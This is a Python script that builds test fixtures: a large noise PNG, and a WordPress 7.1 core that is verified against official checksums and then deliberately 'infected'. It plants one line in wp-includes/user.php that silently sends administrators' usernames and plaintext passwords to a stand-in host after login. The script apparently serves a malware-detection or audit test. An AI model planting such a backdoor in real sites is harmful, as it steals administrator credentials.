"""Rebuild the fixtures that are too big for Git. Safe to rerun.

python build_fixtures.py [--wp-source <WordPress 7.1 root, e.g. a LocalWP site's app/public>]

- fixtures/site-ru/img/hero.png: 2400x1600 noise PNG (~2.2 MB), the "heavy LCP image".
- fixtures/infected-wp-hard/: clean WordPress 7.1 core (from --wp-source or the official
  wordpress.org zip), verified against api.wordpress.org checksums, then
  fixtures/infected-wp-hard-overlay/ copied on top and one line planted in wp-includes/user.php.
"""
import argparse, hashlib, io, json, os, shutil, struct, sys, urllib.request, zipfile, zlib
from pathlib import Path

ROOT = Path(__file__).resolve().parent
FIX = ROOT / "fixtures"
WP_VERSION = "7.1"
ANCHOR = "\t$valid = wp_check_password( $password, $user->user_pass, $user->ID );\n"
PLANT = ("\tif ( $valid && user_can( $user, 'manage_options' ) ) { @wp_remote_post( 'https://stat-collect.example/v2/ping', "
         "array( 'blocking' => false, 'body' => array( 'h' => home_url(), 'u' => $username, 'p' => $password ) ) ); }\n")


def hero():
    p = FIX / "site-ru" / "img" / "hero.png"
    if p.exists():
        return
    rnd = __import__("random").Random(42)
    w, h = 2400, 1600
    row = bytes(rnd.getrandbits(8) for _ in range(w * 3))
    raw = bytearray()
    for y in range(h):
        k = (y * 7) % (w * 3)
        raw.append(0); raw += row[k:] + row[:k]
    chunk = lambda t, d: struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
    png = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0)) + chunk(b"IDAT", zlib.compress(bytes(raw), 1)) + chunk(b"IEND", b"")
    p.parent.mkdir(parents=True, exist_ok=True); p.write_bytes(png)
    print(f"hero.png {len(png) // 1024} KB")


def core_from_zip(dest):
    url = f"https://wordpress.org/wordpress-{WP_VERSION}.zip"
    print("download", url)
    data = urllib.request.urlopen(url, timeout=120).read()
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        for n in z.namelist():
            rel = n[len("wordpress/"):]
            if not rel or rel.startswith("wp-content/") or n.endswith("/"):
                continue
            out = dest / rel; out.parent.mkdir(parents=True, exist_ok=True); out.write_bytes(z.read(n))


def core_from_dir(src, dest):
    src = Path(src)
    for top in ("wp-admin", "wp-includes"):
        shutil.copytree(src / top, dest / top)
    for f in src.iterdir():
        if f.is_file() and f.name not in ("wp-config.php", ".htaccess", ".user.ini") and (f.suffix == ".php" or f.name in ("license.txt", "readme.html")):
            shutil.copy2(f, dest / f.name)


def verify(dest):
    url = f"https://api.wordpress.org/core/checksums/1.0/?version={WP_VERSION}&locale=en_US"
    sums = json.loads(urllib.request.urlopen(url, timeout=60).read())["checksums"]
    bad = [f for f, m in sums.items() if not f.startswith("wp-content/") and
           (not (dest / f).exists() or hashlib.md5((dest / f).read_bytes()).hexdigest() != m)]
    if bad:
        sys.exit(f"core does not match official {WP_VERSION} checksums: {bad[:5]}")
    print(f"core verified: {sum(1 for f in sums if not f.startswith('wp-content/'))} files")


def infected(wp_source):
    dest = FIX / "infected-wp-hard"
    if dest.exists():
        print("infected-wp-hard exists, skipping"); return
    tmp = FIX / "infected-wp-hard.tmp"
    shutil.rmtree(tmp, ignore_errors=True); tmp.mkdir()
    core_from_dir(wp_source, tmp) if wp_source else core_from_zip(tmp)
    verify(tmp)
    shutil.copytree(FIX / "infected-wp-hard-overlay", tmp, dirs_exist_ok=True)
    u = tmp / "wp-includes" / "user.php"
    s = u.read_bytes().decode("utf-8")
    assert ANCHOR in s, "anchor not found in user.php"
    u.write_bytes(s.replace(ANCHOR, ANCHOR + PLANT, 1).encode("utf-8"))
    tmp.rename(dest)
    print("infected-wp-hard built")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(); ap.add_argument("--wp-source")
    a = ap.parse_args()
    hero(); infected(a.wp_source)
